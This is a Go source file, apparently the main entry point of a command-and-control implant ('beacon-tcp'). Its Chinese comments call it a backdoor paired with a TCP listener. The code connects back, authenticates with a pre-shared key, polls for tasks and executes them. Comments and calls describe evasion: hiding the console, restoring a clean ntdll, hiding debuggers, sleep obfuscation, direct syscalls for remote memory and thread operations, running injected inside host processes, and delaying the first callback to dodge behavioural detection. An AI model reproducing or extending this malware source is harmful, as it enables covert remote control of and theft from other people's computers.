// Command beacon-tcp 是玄同 TCP 监听器（spec=tcp/v1）的配套后门。
//
// 它与监听器成对工作：连上 XTLP/1 数据面 → 完成 PSK 握手 → 循环 POLL 领任务
// → 执行 → RESULT 回写。控制通道只认 XTLP/1，只持有 1 个 PSK；所有任务内容由
// master 拼好、监听器原样中转，本程序按任务类型解释执行。
//
// # 为什么锁 go 1.20
//
// Win7 只支持到 Go 1.20（Go 1.21+ 要求 Win10/Server2016）。因此本模块声明
// go 1.20、只用标准库，并且不引用 xuantong/sdk（后者声明 go 1.27，go 1.20 无法
// 编译它）——线上格式共用 xuantong/tcpproto（同为 go 1.20 的纯标准库模块）。
//
// # 用法
//
//	beacon-tcp -init                 # 生成 beacon.json（内含 PSK，0600）
//	beacon-tcp                       # 读 beacon.json 并回连
//	beacon-tcp -listener 10.0.0.5:27901 -psk <64位hex>   # 命令行覆盖
package main

import (
	"context"
	"flag"
	"fmt"
	"log"
	"os"
	"os/signal"
	"syscall"
	"time"
)

// 运行时护栏。
const (
	// minBackoff / maxBackoff 是断线重连的退避区间。
	minBackoff = 3 * time.Second
	maxBackoff = 30 * time.Second
	// dialTimeout 是建连超时。
	dialTimeout = 10 * time.Second
	// pollIntervalFloor 是轮询间隔下限：避免 sleep=0 把监听器和本机都打满。
	pollIntervalFloor = 1 * time.Second
	// handshakeTimeout 是握手阶段的读写超时。
	handshakeTimeout = 15 * time.Second
)

func main() {
	// 反射/注入实例判定必须早于 hideConsoleWindow：注入实例跑在宿主进程里，
	// 控制台属于宿主。判定结果同时决定内部模式是否可信（宿主 argv 不可信）。
	reflected := runningReflected()

	// 内部模式（PE 插件子进程）的轻量预解析。必须在
	// hideConsoleWindow / stealthStart / flag.Parse 之前完成：嵌入配置的载荷
	// 绝不能把宿主 argv 交给 flag.Parse（未知参数会 os.Exit(2) 带走宿主）。
	internal := resolveInternalMode(os.Args[1:], reflected)

	// 无黑窗：默认构建是 GUI 子系统（-H=windowsgui），这里为空转；只有控制台
	// 调试版才会命中并脱离控制台。放在最早期，避免窗口闪一下。
	//
	// 反射/注入实例跳过：此时 GetConsoleWindow 返回的是宿主进程的控制台，
	// FreeConsole 会把宿主控制台一起摘掉（对 cmd/powershell 等宿主是明显副作用）。
	if !reflected {
		hideConsoleWindow()
	}

	// 进程级隐蔽初始化尽量早做：恢复 ntdll 干净副本、隐藏调试器附加、安静化
	// 控制台。失败只降级（见 stealthStart），不影响后门功能。
	//
	// 这里不按反射实例门控：睡眠混淆必须忽略 Ctrl+C（否则加密窗口里 Go 的信号
	// 处理可能执行已加密的代码页），且注入实例同样依赖 Nt 直接调用层（0xB4/0xA3
	// 的远程内存/线程原语）。已知副作用：宿主控制台的 Ctrl+C 会被忽略。
	stealthStart()

	// 子进程模式（PE 插件隔离执行）必须在装载配置之前分流：子进程只做事，
	// 不连监听器、不读密钥文件。
	childKind := flag.String("run-plugin", "", "内部使用：以子进程方式执行插件（pe）")
	childEntry := flag.String("run-plugin-entry", defaultPluginEntry, "内部使用：子进程执行的插件入口")
	configPath := flag.String("c", "./beacon.json", "配置文件路径")
	flag.StringVar(configPath, "config", "./beacon.json", "配置文件路径（-c 的别名）")
	listener := flag.String("listener", "", "覆盖监听器地址（host:port）")
	pskHex := flag.String("psk", "", "覆盖 PSK（64 位 hex）")
	sleep := flag.Int("sleep", 0, "覆盖心跳间隔（秒）")
	initOnly := flag.Bool("init", false, "只生成/补齐配置文件后退出")
	once := flag.Bool("once", false, "领一条任务执行完就退出（自测用）")
	maskTest := flag.Bool("mask-test", false, "内部测试：反复执行睡眠混淆并打印自检标记")

	if embeddedConfigValue == "" {
		// 手工/空配置构建：保持原有 CLI 行为（包括 -run-plugin / -mask-test）。
		flag.Parse()
		if *childKind != "" {
			runPluginChild(*childKind, *childEntry)
			return
		}
		if *maskTest {
			runSleepMaskSelfTest()
			return
		}
	} else {
		// 嵌入配置（注入/克隆/生成载荷）：跳过 flag.Parse，只响应预解析出的
		// 内部模式（PE 插件子进程）；其余宿主 argv 一律忽略，配置全部来自编译期注入。
		//
		// 为什么不用 flag 变量：flag.Parse 遇到宿主 argv 里的未知参数会直接
		// os.Exit(2)，把宿主进程带走；这里只认内部参数，其它一律当不存在。
		//
		// 为什么不在这里响应 -mask-test：那是排障自检，只在手工空配置构建里
		// 使用（见 tools/maskscan/README.md）。若在嵌入配置分支引用自检入口，
		// 链接器会把自检 marker 与 XT_MASK_* 调试串保留进所有生成载荷，增加
		// 静态特征——保持 DCE 掉它们比多一个调试入口更重要。
		if internal.PluginKind != "" {
			runPluginChild(internal.PluginKind, internal.PluginEntry)
			return
		}
	}

	cfg, created, err := loadConfig(*configPath, override{listener: *listener, psk: *pskHex, sleep: *sleep})
	if err != nil {
		log.Fatalf("装载配置失败：%v", err)
	}
	if created {
		log.Printf("已生成配置：%s（权限 0600，内含 PSK）", *configPath)
	}
	if *initOnly {
		fmt.Fprintf(os.Stderr, "配置已就绪：%s\n监听器地址：%s\n", *configPath, cfg.ListenerAddr)
		return
	}
	b, err := newBeacon(cfg)
	if err != nil {
		log.Fatalf("初始化失败：%v", err)
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	log.Printf("后门启动：beacon_id=%s，主机=%s，监听器=%s，sleep=%ds",
		b.host.BeaconID, b.host.Hostname, cfg.ListenerAddr, b.sleepSeconds())
	// 首次回连前随机等待：打散「进程刚启动就外联」的行为特征。
	startupDelay(cfg.StartupDelaySeconds)
	if err := b.runLoop(ctx, *once); err != nil {
		log.Printf("退出：%v", err)
	}
}
